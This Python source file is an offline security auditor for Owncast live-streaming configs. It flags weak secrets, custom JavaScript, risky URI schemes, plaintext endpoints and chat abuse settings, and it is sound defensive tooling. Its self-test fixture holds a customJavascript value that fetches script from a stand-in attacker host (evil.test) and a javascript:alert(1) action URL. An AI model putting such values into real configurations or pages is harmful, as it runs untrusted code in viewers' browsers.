#!/usr/bin/env python3
"""Owncast Live Streaming Config (JSON/YAML) Security Auditor (offline)."""
import argparse
import json
import math
import re
import sys
from pathlib import Path
from urllib.parse import urlparse

WEAK_KEYS = {"abc123", "changeme", "password", "owncast", "streamkey", "secret", "admin", "123456"}


def shannon_entropy(s: str) -> float:
    if not s:
        return 0.0
    freq: dict[str, int] = {}
    for ch in s:
        freq[ch] = freq.get(ch, 0) + 1
    n = len(s)
    return -sum((c / n) * math.log2(c / n) for c in freq.values())


def parse_simple_yaml(text: str) -> dict:
    """Parse nested YAML mappings, scalar lists, and list-of-dicts for Owncast configs without external deps."""
    root: dict = {}
    stack: list[tuple[int, dict]] = [(-1, root)]
    current_list_key: tuple[dict, str, int] | None = None
    active_list_item: tuple[int, dict] | None = None

    for raw in text.splitlines():
        if not raw.strip() or raw.lstrip().startswith("#"):
            continue
        indent = len(raw) - len(raw.lstrip(" "))
        stripped = raw.strip()

        if stripped.startswith("- "):
            item_val = stripped[2:].strip()
            if current_list_key and indent >= current_list_key[2]:
                parent, key, _ = current_list_key
                if isinstance(parent.get(key), dict) and not parent[key]:
                    parent[key] = []
                    if stack and stack[-1][1] == {}:
                        stack.pop()
                if isinstance(parent.get(key), list):
                    if ":" in item_val and not item_val.startswith(("http://", "https://", "javascript:", "data:", "vbscript:")):
                        ik, iv = item_val.split(":", 1)
                        ik = ik.strip().strip('"').strip("'")
                        iv = iv.strip()
                        if not (len(iv) >= 2 and iv[0] in ('"', "'")):
                            iv = re.split(r"\s+#", iv, maxsplit=1)[0].strip()
                        obj = {ik: _coerce_scalar(iv)}
                        parent[key].append(obj)
                        active_list_item = (indent, obj)
                    else:
                        parent[key].append(_coerce_scalar(item_val))
                        active_list_item = None
            continue

        # Continuation keys inside a YAML list-of-dicts item
        if active_list_item and indent > active_list_item[0] and ":" in stripped:
            ik, iv = stripped.split(":", 1)
            ik = ik.strip().strip('"').strip("'")
            iv = iv.strip()
            if not (len(iv) >= 2 and iv[0] in ('"', "'")):
                iv = re.split(r"\s+#", iv, maxsplit=1)[0].strip()
            active_list_item[1][ik] = _coerce_scalar(iv)
            continue

        active_list_item = None
        current_list_key = None
        if ":" not in stripped:
            continue
        k, v = stripped.split(":", 1)
        k = k.strip().strip('"').strip("'")
        v = v.strip()

        while len(stack) > 1 and indent <= stack[-1][0]:
            stack.pop()
        parent = stack[-1][1]

        if not v or v.startswith("#"):
            parent[k] = {}
            stack.append((indent, parent[k]))
            current_list_key = (parent, k, indent)
        elif v == "[]":
            parent[k] = []
        else:
            if not (len(v) >= 2 and v[0] in ('"', "'")):
                v = re.split(r"\s+#", v, maxsplit=1)[0].strip()
            parent[k] = _coerce_scalar(v)

    return root


def _coerce_scalar(val: str):
    if len(val) >= 2 and val[0] == val[-1] and val[0] in ('"', "'"):
        return val[1:-1]
    low = val.lower()
    if low == "true":
        return True
    if low == "false":
        return False
    if low in {"null", "none", "~"}:
        return None
    if re.match(r"^-?\d+$", val):
        return int(val)
    return val


def load_owncast_config(text: str) -> dict:
    s = text.strip()
    if s.startswith("{"):
        return json.loads(s)
    return parse_simple_yaml(text)


def audit_owncast(cfg: dict) -> list[dict]:
    findings: list[dict] = []

    def add(rule_id: str, severity: str, key: str, msg: str, fix: str):
        findings.append({"rule_id": rule_id, "severity": severity, "key": key, "message": msg, "remediation": fix})

    # 1. Stream key & admin password strength (evaluated independently when present)
    def _is_weak_secret(val: str) -> bool:
        return not val or val.lower() in WEAK_KEYS or len(val) < 16 or shannon_entropy(val) < 3.0

    has_sk = "streamKey" in cfg
    has_ap = "adminPassword" in cfg
    if not has_sk and not has_ap:
        add("OWN-001", "CRITICAL", "streamKey",
            "Neither streamKey nor adminPassword is configured.",
            "Set strong random >=24-char secrets for streamKey and adminPassword.")
    else:
        if has_sk and _is_weak_secret(str(cfg.get("streamKey") or "").strip()):
            add("OWN-001", "CRITICAL", "streamKey",
                "streamKey is missing, default ('abc123'), short (<16 chars), or low entropy.",
                "Rotate Owncast streamKey to a random >=24-char secret.")
        if has_ap and _is_weak_secret(str(cfg.get("adminPassword") or "").strip()):
            add("OWN-001", "CRITICAL", "adminPassword",
                "adminPassword is missing, default ('abc123'), short (<16 chars), or low entropy.",
                "Rotate Owncast adminPassword to a random >=24-char secret.")

    # 2. Custom JavaScript XSS / supply-chain surface
    custom_js = str(cfg.get("customJavascript") or "").strip()
    if custom_js:
        add("OWN-002", "HIGH", "customJavascript",
            "customJavascript is configured; unreviewed or remote JS runs in every viewer's browser.",
            "Audit customJavascript carefully and avoid loading third-party scripts without SRI.")

    # 3. External actions using javascript: or plaintext http://
    actions = cfg.get("externalActions") or []
    if isinstance(actions, list):
        for idx, act in enumerate(actions):
            url = str(act.get("url", "") if isinstance(act, dict) else act).strip()
            if not url:
                continue
            try:
                u = urlparse(url)
                if u.scheme.lower() in {"javascript", "data", "vbscript"}:
                    add("OWN-003", "CRITICAL", f"externalActions[{idx}].url",
                        f"externalActions contains a dangerous {u.scheme.lower()}: URI (stored XSS vector).",
                        "Replace with an https:// URL.")
                elif u.scheme.lower() == "http" and (u.hostname or "").lower() not in {"localhost", "127.0.0.1"}:
                    add("OWN-003", "MEDIUM", f"externalActions[{idx}].url",
                        f"externalActions[{idx}] uses plaintext http:// URL '{url}'.",
                        "Use https:// for all external action links.")
            except ValueError:
                pass

    # 4. Federation enabled without HTTPS instanceUrl
    fed = cfg.get("federation") or {}
    if isinstance(fed, dict) and bool(fed.get("enabled", False)):
        inst_url = str(cfg.get("instanceUrl") or fed.get("instanceUrl") or "").strip()
        try:
            u = urlparse(inst_url)
            if u.scheme != "https" or not u.hostname:
                add("OWN-004", "HIGH", "federation.enabled",
                    "ActivityPub federation is enabled without a valid https:// instanceUrl.",
                    "Configure instanceUrl with HTTPS before enabling federation.")
        except ValueError:
            add("OWN-004", "HIGH", "instanceUrl", "instanceUrl is malformed.", "Use a valid https:// URL.")

    # 5. S3 storage security (plaintext endpoint or inline secret)
    s3 = cfg.get("s3") or {}
    if isinstance(s3, dict) and bool(s3.get("enabled", False)):
        ep = str(s3.get("endpoint") or "").strip()
        if ep.lower().startswith("http://"):
            add("OWN-005", "HIGH", "s3.endpoint",
                f"S3 endpoint '{ep}' uses plaintext HTTP, exposing HLS uploads and credentials.",
                "Use an https:// S3 endpoint.")
        if str(s3.get("secret") or "").strip():
            add("OWN-006", "MEDIUM", "s3.secret",
                "S3 secret key is stored in plaintext inside the exported config file.",
                "Restrict config file permissions (0600) and rotate scoped bucket-only S3 keys.")

    # 6. Chat spam / abuse surface
    chat_disabled = bool(cfg.get("chatDisabled", False))
    chat_auth = bool(cfg.get("chatRequireAuthentication", False))
    chat_spam = bool(cfg.get("chatSpamProtectionEnabled", True))
    if not chat_disabled and not chat_auth and not chat_spam:
        add("OWN-007", "MEDIUM", "chatSpamProtectionEnabled",
            "Public chat is enabled without authentication or spam protection.",
            "Enable chatSpamProtectionEnabled or require IndieAuth/Fediverse authentication.")

    # 7. Public directory listing with weak security
    yp = cfg.get("yp") or {}
    if isinstance(yp, dict) and bool(yp.get("enabled", False)):
        if any(f["rule_id"] == "OWN-001" for f in findings):
            add("OWN-008", "HIGH", "yp.enabled",
                "Instance is advertised in the public Owncast Directory while using a weak streamKey.",
                "Harden streamKey/adminPassword before enabling yp.enabled.")

    # 8. Web server bind address exposure
    web_host = str(cfg.get("webServerBind") or cfg.get("listenAddress") or "").strip()
    if web_host in {"0.0.0.0", "::"} and not str(cfg.get("instanceUrl") or "").strip().lower().startswith("https://"):
        add("OWN-009", "MEDIUM", "webServerBind",
            f"Web server binds publicly on '{web_host}' without an HTTPS instanceUrl configured.",
            "Bind to 127.0.0.1 behind a TLS-terminating reverse proxy.")

    return findings


def summarize(findings: list[dict]) -> dict:
    counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0}
    for f in findings:
        counts[f["severity"]] += 1
    score = max(0, 100 - counts["CRITICAL"] * 30 - counts["HIGH"] * 18 - counts["MEDIUM"] * 10 - counts["LOW"] * 4)
    return {"score": score, "counts": counts, "total_findings": len(findings), "findings": findings}


def run_self_test() -> None:
    bad_json = json.dumps({
        "streamKey": "abc123",
        "customJavascript": "fetch('http://evil.test/x.js')",
        "externalActions": [{"title": "Donate", "url": "javascript:alert(1)"}],
        "instanceUrl": "http://stream.example.com",
        "federation": {"enabled": True},
        "s3": {"enabled": True, "endpoint": "http://minio.local:9000", "secret": "mysecretkey"},
        "chatDisabled": False,
        "chatRequireAuthentication": False,
        "chatSpamProtectionEnabled": False,
        "yp": {"enabled": True},
        "webServerBind": "0.0.0.0",
    })
    r_bad = summarize(audit_owncast(load_owncast_config(bad_json)))
    ids = {f["rule_id"] for f in r_bad["findings"]}
    expected = {f"OWN-00{i}" for i in range(1, 10)}
    assert expected == ids, f"Expected {expected}, got {ids}"

    good_yaml = """
    streamKey: "k9X!mP2qL7vN4bR8cT1wY6zA3dF5gH0j"
    instanceUrl: "https://live.internal.example"
    webServerBind: "127.0.0.1"
    chatDisabled: false
    chatRequireAuthentication: true
    chatSpamProtectionEnabled: true
    federation:
      enabled: true
    s3:
      enabled: false
    yp:
      enabled: false
    """
    r_good = summarize(audit_owncast(load_owncast_config(good_yaml)))
    assert r_good["total_findings"] == 0 and r_good["score"] == 100
    print(f"OWNCAST SELF-TEST PASS: bad_findings={r_bad['total_findings']} (score={r_bad['score']}), good_findings={r_good['total_findings']} (score={r_good['score']})")


def main() -> int:
    parser = argparse.ArgumentParser(description="Owncast JSON/YAML Security Auditor")
    parser.add_argument("config_file", nargs="?", help="Path to Owncast JSON or YAML config")
    parser.add_argument("--json", action="store_true", help="Output JSON report")
    parser.add_argument("--self-test", action="store_true", help="Run built-in self-tests")
    args = parser.parse_args()

    if args.self_test:
        run_self_test()
        return 0
    if not args.config_file:
        parser.error("Provide a config file path or --self-test")

    try:
        raw = Path(args.config_file).read_text(encoding="utf-8")
        cfg = load_owncast_config(raw)
    except (OSError, UnicodeDecodeError, json.JSONDecodeError) as exc:
        print(f"Error loading {args.config_file}: {exc}", file=sys.stderr)
        return 1
    report = summarize(audit_owncast(cfg))
    if args.json:
        print(json.dumps(report, indent=2))
    else:
        print(f"Owncast Security Score: {report['score']}/100 ({report['total_findings']} findings)")
        for f in report["findings"]:
            print(f"[{f['severity']}] {f['rule_id']} ({f['key']}): {f['message']}")
    return 2 if report["counts"]["CRITICAL"] or report["counts"]["HIGH"] else 0


if __name__ == "__main__":
    sys.exit(main())
